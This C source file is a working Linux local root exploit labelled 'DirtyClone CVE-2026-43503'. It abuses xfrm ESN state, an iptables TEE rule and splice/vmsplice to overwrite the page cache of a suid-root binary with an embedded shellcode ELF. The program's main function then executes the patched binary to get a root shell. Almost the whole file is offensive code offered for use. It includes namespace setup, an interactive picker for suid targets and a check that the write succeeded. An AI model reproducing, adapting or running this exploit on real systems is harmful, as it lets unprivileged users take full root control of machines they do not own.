#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include <arpa/inet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>

#include <linux/if.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <linux/xfrm.h>

#ifndef UDP_ENCAP
#define UDP_ENCAP 100
#endif
#ifndef UDP_ENCAP_ESPINUDP
#define UDP_ENCAP_ESPINUDP 2
#endif
#ifndef SOL_UDP
#define SOL_UDP 17
#endif

#define ENC_PORT 4500
#define SEQ_VAL 200
#define REPLAY_SEQ 100
#define PATCH_OFFSET 0
#define PAYLOAD_LEN 192
#define ENTRY_OFFSET 0x78
#define TEE_GATEWAY "10.99.0.2"

static const char *SUID_DIRS[] = {
    "/usr/bin",
    "/bin",
    "/usr/sbin",
    "/sbin",
    "/usr/local/bin",
    "/usr/local/sbin",
    NULL,
};

static int VERBOSE = 0;

#define DBG(...)                              \
    do {                                      \
        if (VERBOSE) {                        \
            fprintf(stderr, "[dc] ");         \
            fprintf(stderr, __VA_ARGS__);     \
            fputc('\n', stderr);              \
        }                                     \
    } while (0)

static const uint8_t SHELL_ELF[PAYLOAD_LEN] = {
    0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x02, 0x00, 0x3E, 0x00, 0x01, 0x00, 0x00, 0x00, 0x78, 0x00, 0x40, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x38, 0x00,
    0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x05, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0xB8, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x31, 0xFF, 0x31, 0xF6, 0x31, 0xC0,
    0xB0, 0x6A, 0x0F, 0x05, 0xB0, 0x69, 0x0F, 0x05, 0xB0, 0x74, 0x0F, 0x05, 0x6A, 0x00,
    0x48, 0x8D, 0x05, 0x12, 0x00, 0x00, 0x00, 0x50, 0x48, 0x89, 0xE2, 0x48, 0x8D, 0x3D,
    0x12, 0x00, 0x00, 0x00, 0x31, 0xF6, 0x6A, 0x3B, 0x58, 0x0F, 0x05, 0x54, 0x45, 0x52,
    0x4D, 0x3D, 0x78, 0x74, 0x65, 0x72, 0x6D, 0x00, 0x2F, 0x62, 0x69, 0x6E, 0x2F, 0x73,
    0x68, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
};

static int one(const char *path, const char *buf)
{
    int fd = open(path, O_WRONLY);
    if (fd < 0) {
        return -1;
    }
    int n = write(fd, buf, strlen(buf));
    close(fd);
    return n;
}

static int two(const char *fmt, ...)
{
    char cmd[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(cmd, sizeof(cmd), fmt, ap);
    va_end(ap);
    int rc = system(cmd);
    DBG("cmd: %s -> %d", cmd, rc);
    return rc;
}

static const char *three(const char *const *cands)
{
    for (int i = 0; cands[i]; i++) {
        if (access(cands[i], X_OK) == 0) {
            return cands[i];
        }
    }
    return NULL;
}

static void four(void)
{
    uid_t real_uid = getuid();
    gid_t real_gid = getgid();
    if (unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0) {
        DBG("unshare: %s", strerror(errno));
        exit(1);
    }
    one("/proc/self/setgroups", "deny");
    char map[64];
    snprintf(map, sizeof(map), "0 %u 1", real_uid);
    if (one("/proc/self/uid_map", map) < 0) {
        DBG("uid_map: %s", strerror(errno));
        exit(1);
    }
    snprintf(map, sizeof(map), "0 %u 1", real_gid);
    if (one("/proc/self/gid_map", map) < 0) {
        DBG("gid_map: %s", strerror(errno));
        exit(1);
    }
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) {
        DBG("socket: %s", strerror(errno));
        exit(1);
    }
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, "lo", IFNAMSIZ);
    if (ioctl(s, SIOCGIFFLAGS, &ifr) < 0) {
        DBG("SIOCGIFFLAGS: %s", strerror(errno));
        exit(1);
    }
    ifr.ifr_flags |= IFF_UP | IFF_RUNNING;
    if (ioctl(s, SIOCSIFFLAGS, &ifr) < 0) {
        DBG("SIOCSIFFLAGS: %s", strerror(errno));
        exit(1);
    }
    close(s);
}

static int five(void)
{
    if (getenv("DIRTYCLONE_NO_TEE")) {
        DBG("TEE step skipped (DIRTYCLONE_NO_TEE set)");
        return 0;
    }

    static const char *const ip_cands[] = {
        "/usr/sbin/ip", "/sbin/ip", "/usr/bin/ip", "ip", NULL
    };
    static const char *const ipt_cands[] = {
        "/usr/sbin/iptables-legacy", "/sbin/iptables-legacy",
        "/usr/local/bin/iptables-legacy", "iptables-legacy",
        "/usr/sbin/iptables", "/sbin/iptables", "iptables", NULL
    };

    const char *ip = three(ip_cands);
    const char *ipt = three(ipt_cands);
    if (!ipt) {
        DBG("iptables/iptables-legacy not found");
        return -1;
    }
    DBG("using iptables: %s", ipt);

    if (ip) {
        two("%s addr add %s/32 dev lo 2>/dev/null", ip, TEE_GATEWAY);
        two("%s route add %s/32 dev lo 2>/dev/null", ip, TEE_GATEWAY);
    }

    int rc = two("%s -t mangle -A OUTPUT -p udp --dport %d "
                 "-j TEE --gateway %s",
                 ipt, ENC_PORT, TEE_GATEWAY);
    if (rc != 0) {
        DBG("failed to install TEE rule (xt_TEE loaded?)");
        return -1;
    }
    return 0;
}

static void six(struct nlmsghdr *nlh, int type, const void *data, size_t len)
{
    struct rtattr *rta = (struct rtattr *)((char *)nlh + NLMSG_ALIGN(nlh->nlmsg_len));
    rta->rta_type = type;
    rta->rta_len = RTA_LENGTH(len);
    memcpy(RTA_DATA(rta), data, len);
    nlh->nlmsg_len = NLMSG_ALIGN(nlh->nlmsg_len) + RTA_ALIGN(rta->rta_len);
}

static int seven(uint32_t spi, uint32_t patch_seqhi)
{
    int sk = socket(AF_NETLINK, SOCK_RAW, NETLINK_XFRM);
    if (sk < 0) {
        return -1;
    }
    struct sockaddr_nl nl = {.nl_family = AF_NETLINK};
    if (bind(sk, (struct sockaddr *)&nl, sizeof(nl)) < 0) {
        close(sk);
        return -1;
    }

    char buf[4096] = {0};
    struct nlmsghdr *nlh = (struct nlmsghdr *)buf;
    nlh->nlmsg_type = XFRM_MSG_NEWSA;
    nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
    nlh->nlmsg_pid = getpid();
    nlh->nlmsg_seq = 1;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(struct xfrm_usersa_info));

    struct xfrm_usersa_info *xs = (struct xfrm_usersa_info *)NLMSG_DATA(nlh);
    xs->id.daddr.a4 = inet_addr("127.0.0.1");
    xs->id.spi = htonl(spi);
    xs->id.proto = IPPROTO_ESP;
    xs->saddr.a4 = inet_addr("127.0.0.1");
    xs->family = AF_INET;
    xs->mode = XFRM_MODE_TRANSPORT;
    xs->replay_window = 0;
    xs->reqid = 0x1234;
    xs->flags = XFRM_STATE_ESN;
    xs->lft.soft_byte_limit = (uint64_t)-1;
    xs->lft.hard_byte_limit = (uint64_t)-1;
    xs->lft.soft_packet_limit = (uint64_t)-1;
    xs->lft.hard_packet_limit = (uint64_t)-1;
    xs->sel.family = AF_INET;
    xs->sel.prefixlen_d = 32;
    xs->sel.prefixlen_s = 32;
    xs->sel.daddr.a4 = inet_addr("127.0.0.1");
    xs->sel.saddr.a4 = inet_addr("127.0.0.1");

    char alg_auth[sizeof(struct xfrm_algo_auth) + 32];
    memset(alg_auth, 0, sizeof(alg_auth));
    struct xfrm_algo_auth *aa = (struct xfrm_algo_auth *)alg_auth;
    strncpy(aa->alg_name, "hmac(sha256)", sizeof(aa->alg_name) - 1);
    aa->alg_key_len = 32 * 8;
    aa->alg_trunc_len = 128;
    memset(aa->alg_key, 0xAA, 32);
    six(nlh, XFRMA_ALG_AUTH_TRUNC, alg_auth, sizeof(alg_auth));

    char alg_crypt[sizeof(struct xfrm_algo) + 16];
    memset(alg_crypt, 0, sizeof(alg_crypt));
    struct xfrm_algo *ea = (struct xfrm_algo *)alg_crypt;
    strncpy(ea->alg_name, "cbc(aes)", sizeof(ea->alg_name) - 1);
    ea->alg_key_len = 16 * 8;
    memset(ea->alg_key, 0xBB, 16);
    six(nlh, XFRMA_ALG_CRYPT, alg_crypt, sizeof(alg_crypt));

    struct xfrm_encap_tmpl enc;
    memset(&enc, 0, sizeof(enc));
    enc.encap_type = UDP_ENCAP_ESPINUDP;
    enc.encap_sport = htons(ENC_PORT);
    enc.encap_dport = htons(ENC_PORT);
    enc.encap_oa.a4 = 0;
    six(nlh, XFRMA_ENCAP, &enc, sizeof(enc));

    char esn_buf[sizeof(struct xfrm_replay_state_esn) + 4];
    memset(esn_buf, 0, sizeof(esn_buf));
    struct xfrm_replay_state_esn *esn = (struct xfrm_replay_state_esn *)esn_buf;
    esn->bmp_len = 1;
    esn->oseq = 0;
    esn->seq = REPLAY_SEQ;
    esn->oseq_hi = 0;
    esn->seq_hi = patch_seqhi;
    esn->replay_window = 32;
    six(nlh, XFRMA_REPLAY_ESN_VAL, esn_buf, sizeof(esn_buf));

    if (send(sk, nlh, nlh->nlmsg_len, 0) < 0) {
        close(sk);
        return -1;
    }
    char rbuf[4096];
    int n = recv(sk, rbuf, sizeof(rbuf), 0);
    if (n < 0) {
        close(sk);
        return -1;
    }
    struct nlmsghdr *rh = (struct nlmsghdr *)rbuf;
    if (rh->nlmsg_type == NLMSG_ERROR) {
        struct nlmsgerr *e = NLMSG_DATA(rh);
        if (e->error) {
            close(sk);
            return -1;
        }
    }
    close(sk);
    return 0;
}

static int eight(const char *path, off_t offset, uint32_t spi)
{
    int sk_recv = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_recv < 0) {
        return -1;
    }
    int one_opt = 1;
    setsockopt(sk_recv, SOL_SOCKET, SO_REUSEADDR, &one_opt, sizeof(one_opt));
    struct sockaddr_in sa_d = {
        .sin_family = AF_INET,
        .sin_port = htons(ENC_PORT),
        .sin_addr = {inet_addr("127.0.0.1")},
    };
    if (bind(sk_recv, (struct sockaddr *)&sa_d, sizeof(sa_d)) < 0) {
        close(sk_recv);
        return -1;
    }
    int encap = UDP_ENCAP_ESPINUDP;
    if (setsockopt(sk_recv, IPPROTO_UDP, UDP_ENCAP, &encap, sizeof(encap)) < 0) {
        close(sk_recv);
        return -1;
    }
    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) {
        close(sk_recv);
        return -1;
    }
    if (connect(sk_send, (struct sockaddr *)&sa_d, sizeof(sa_d)) < 0) {
        close(sk_send);
        close(sk_recv);
        return -1;
    }
    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) {
        close(sk_send);
        close(sk_recv);
        return -1;
    }
    int pfd[2];
    if (pipe(pfd) < 0) {
        close(file_fd);
        close(sk_send);
        close(sk_recv);
        return -1;
    }

    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(spi);
    *(uint32_t *)(hdr + 4) = htonl(SEQ_VAL);
    memset(hdr + 8, 0xCC, 16);

    struct iovec iov_h = {.iov_base = hdr, .iov_len = sizeof(hdr)};
    if (vmsplice(pfd[1], &iov_h, 1, 0) != (ssize_t)sizeof(hdr)) {
        close(file_fd);
        close(pfd[0]);
        close(pfd[1]);
        close(sk_send);
        close(sk_recv);
        return -1;
    }
    loff_t off = offset;
    ssize_t s = splice(file_fd, &off, pfd[1], NULL, 16, SPLICE_F_MOVE);
    if (s != 16) {
        close(file_fd);
        close(pfd[0]);
        close(pfd[1]);
        close(sk_send);
        close(sk_recv);
        return -1;
    }
    s = splice(pfd[0], NULL, sk_send, NULL, 24 + 16, SPLICE_F_MOVE);
    usleep(150 * 1000);

    close(file_fd);
    close(pfd[0]);
    close(pfd[1]);
    close(sk_send);
    close(sk_recv);
    return s == 40 ? 0 : -1;
}

static int nine(const char *path, off_t offset, uint8_t want)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        return -1;
    }
    uint8_t got;
    if (pread(fd, &got, 1, offset) != 1) {
        close(fd);
        return -1;
    }
    close(fd);
    return got == want ? 0 : -1;
}

static int ten(const char *target)
{
    four();
    if (five() < 0) {
        return -1;
    }
    usleep(100 * 1000);

    for (int i = 0; i < PAYLOAD_LEN / 4; i++) {
        uint32_t spi = 0xDEADBE10 + i;
        uint32_t seqhi = ((uint32_t)SHELL_ELF[i * 4 + 0] << 24) |
                         ((uint32_t)SHELL_ELF[i * 4 + 1] << 16) |
                         ((uint32_t)SHELL_ELF[i * 4 + 2] << 8) |
                         ((uint32_t)SHELL_ELF[i * 4 + 3]);
        if (seven(spi, seqhi) < 0) {
            DBG("add_xfrm_sa #%d failed", i);
            return -1;
        }
    }
    DBG("installed %d xfrm SAs", PAYLOAD_LEN / 4);

    for (int i = 0; i < PAYLOAD_LEN / 4; i++) {
        uint32_t spi = 0xDEADBE10 + i;
        off_t off = PATCH_OFFSET + i * 4;
        if (eight(target, off, spi) < 0) {
            DBG("do_one_write #%d at off=0x%lx failed", i, (long)off);
            return -1;
        }
    }
    DBG("wrote %d bytes to %s starting at 0x%x", PAYLOAD_LEN, target, PATCH_OFFSET);
    return 0;
}

static const char *eleven(void)
{
    static char found[256][512];
    static dev_t devs[256];
    static ino_t inos[256];
    int count = 0;

    for (int i = 0; SUID_DIRS[i]; i++) {
        DIR *dir = opendir(SUID_DIRS[i]);
        if (!dir) {
            continue;
        }
        struct dirent *ent;
        while ((ent = readdir(dir)) != NULL && count < 256) {
            char path[512];
            snprintf(path, sizeof(path), "%s/%s", SUID_DIRS[i], ent->d_name);
            struct stat st;
            if (stat(path, &st) < 0 || !S_ISREG(st.st_mode) ||
                !(st.st_mode & S_ISUID) || st.st_uid != 0 ||
                access(path, R_OK) < 0) {
                continue;
            }
            int seen = 0;
            for (int j = 0; j < count; j++) {
                if (devs[j] == st.st_dev && inos[j] == st.st_ino) {
                    seen = 1;
                    break;
                }
            }
            if (!seen) {
                strcpy(found[count], path);
                devs[count] = st.st_dev;
                inos[count] = st.st_ino;
                count++;
            }
        }
        closedir(dir);
    }

    for (int i = 1; i < count; i++) {
        char key[512];
        strcpy(key, found[i]);
        int j = i - 1;
        while (j >= 0 && strcmp(found[j], key) > 0) {
            strcpy(found[j + 1], found[j]);
            j--;
        }
        strcpy(found[j + 1], key);
    }

    if (count == 0) {
        return NULL;
    }

    fprintf(stderr, "[*] suid-root binaries:\n");
    for (int i = 0; i < count; i++) {
        fprintf(stderr, "  [%d] %s\n", i + 1, found[i]);
    }
    fprintf(stderr, "choose target: ");
    fflush(stderr);

    char line[64];
    if (!fgets(line, sizeof(line), stdin)) {
        return NULL;
    }
    int choice = atoi(line);
    if (choice < 1 || choice > count) {
        fprintf(stderr, "[-] invalid choice\n");
        return NULL;
    }
    return strdup(found[choice - 1]);
}

static int twelve(const char *path)
{
    const char *name = strrchr(path, '/');
    name = name ? name + 1 : path;

    char backup[256];
    snprintf(backup, sizeof(backup), "/tmp/.backup_%s_%d", name, getpid());

    int src = open(path, O_RDONLY);
    if (src < 0) {
        perror("open src");
        return -1;
    }
    int dst = open(backup, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (dst < 0) {
        perror("open dst");
        close(src);
        return -1;
    }

    char chunk[4096];
    ssize_t n;
    while ((n = read(src, chunk, sizeof(chunk))) > 0) {
        if (write(dst, chunk, n) != n) {
            perror("write");
            close(src);
            close(dst);
            return -1;
        }
    }
    close(src);
    close(dst);
    fprintf(stderr, "[+] backup: %s\n", backup);
    return 0;
}

int main(int argc, char **argv)
{
    int do_exec = 0;
    const char *target = NULL;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "-v") || !strcmp(argv[i], "--verbose")) {
            VERBOSE = 1;
        } else if (!strcmp(argv[i], "-x") || !strcmp(argv[i], "--exec")) {
            do_exec = 1;
        } else if (argv[i][0] != '-') {
            target = argv[i];
        }
    }
    if (getenv("DIRTYCLONE_VERBOSE")) {
        VERBOSE = 1;
    }

    if (getuid() == 0) {
        execlp("/bin/sh", "sh", NULL);
        return 1;
    }

    if (!target) {
        target = eleven();
    }
    if (!target) {
        fprintf(stderr, "[-] no suid-root target found\n");
        return 1;
    }
    if (twelve(target) < 0) {
        fprintf(stderr, "[-] backup failed, aborting\n");
        return 1;
    }

    printf("[*] DirtyClone CVE-2026-43503\n");
    printf("[*] uid=%d euid=%d target=%s\n", getuid(), geteuid(), target);

    pid_t cpid = fork();
    if (cpid < 0) {
        return 1;
    }
    if (cpid == 0) {
        int rc = ten(target);
        _exit(rc == 0 ? 0 : 2);
    }
    int cstatus;
    waitpid(cpid, &cstatus, 0);
    if (!WIFEXITED(cstatus) || WEXITSTATUS(cstatus) != 0) {
        DBG("corruption stage failed (status=0x%x)", cstatus);
        fprintf(stderr, "[-] falhou: etapa de corrupcao\n");
        return 1;
    }

    if (nine(target, ENTRY_OFFSET, 0x31) != 0 ||
        nine(target, ENTRY_OFFSET + 1, 0xFF) != 0) {
        DBG("post-write verify failed (target unchanged)");
        fprintf(stderr, "[-] falhou: page cache nao foi alterado\n");
        return 1;
    }

    printf("[+] %s page cache patched successfully!\n", target);
    if (do_exec) {
        printf("[*] executing target (root shell)...\n");
        const char *base = strrchr(target, '/');
        base = base ? base + 1 : target;
        fprintf(stderr,
                "\n=== RESTORE: cp /tmp/.backup_%s_%d %s && chmod u+s %s ===\n",
                base, getpid(), target, target);
        fflush(stderr);
        execl(target, target, (char *)NULL);
        perror("execl");
        return 1;
    }
    printf("[*] agora execute: %s\n", target);
    return 0;
}
